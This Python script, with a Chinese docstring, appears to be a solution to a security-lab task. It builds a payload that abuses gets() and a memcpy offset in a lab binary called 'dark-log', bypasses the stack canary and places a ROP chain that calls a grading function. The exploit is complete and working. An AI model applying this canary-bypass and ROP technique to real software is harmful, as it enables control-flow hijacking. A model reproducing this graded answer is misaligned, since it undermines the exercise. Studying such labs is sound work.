#!/usr/bin/env python3
"""Task 4: 绕过 attack/dark-log 的栈保护（Canary）。

dark-log 的 input() 里：

    struct log_frame { char expression[128]; char logMsg[128]; int len; char pad[8]; };
    gets(f.expression);                       // 无长度检查
    memcpy(f.logMsg + f.len, f.expression, sizeof(f.expression));

- gets() 最多只能写到 len 字段（偏移 0x100）为止，不碰 rbp-0x8 处的 canary；
- 把 len 改成 0xa8，memcpy 的目标就变成 rbp-0xa0+0xa8 = rbp+8，
  正好是返回地址；它把 expression 的前 128 字节（我们精心排好的
  ROP 链）复制到 rbp+8 开始的位置，而 canary 一个字节都没动。

链与 ROP 任务相同：对齐用的 ret -> pop rdi; ret -> 4 -> grade_eval。
dark-log 没有导入 exit，二进制里也找不到 syscall gadget，所以链尾留 0：
grade_eval 已经打印并 fflush 过，进程随后因非法返回地址结束。
"""
import struct
import sys


def p64(x: int) -> bytes:
    return struct.pack("<Q", x)


RET_ALIGN = 0x401526
POP_RDI = 0x4018A3
GRADE_EVAL = 0x401677
LEN_OFFSET = 0x100     # int len 相对于 expression 的偏移
LEN_VALUE = 0xA8       # rbp-0xa0+0xa8 = rbp+8，即返回地址的位置

chain = b"".join([
    p64(RET_ALIGN),
    p64(POP_RDI),
    p64(4),
    p64(GRADE_EVAL),
    p64(0),
])

payload = chain + b"\x90" * (LEN_OFFSET - len(chain))
payload += struct.pack("<I", LEN_VALUE) + b"\x00" * 4   # len + pad[0:4]

assert len(payload) == 0x108
assert b"\n" not in chain

sys.stdout.buffer.write(payload)
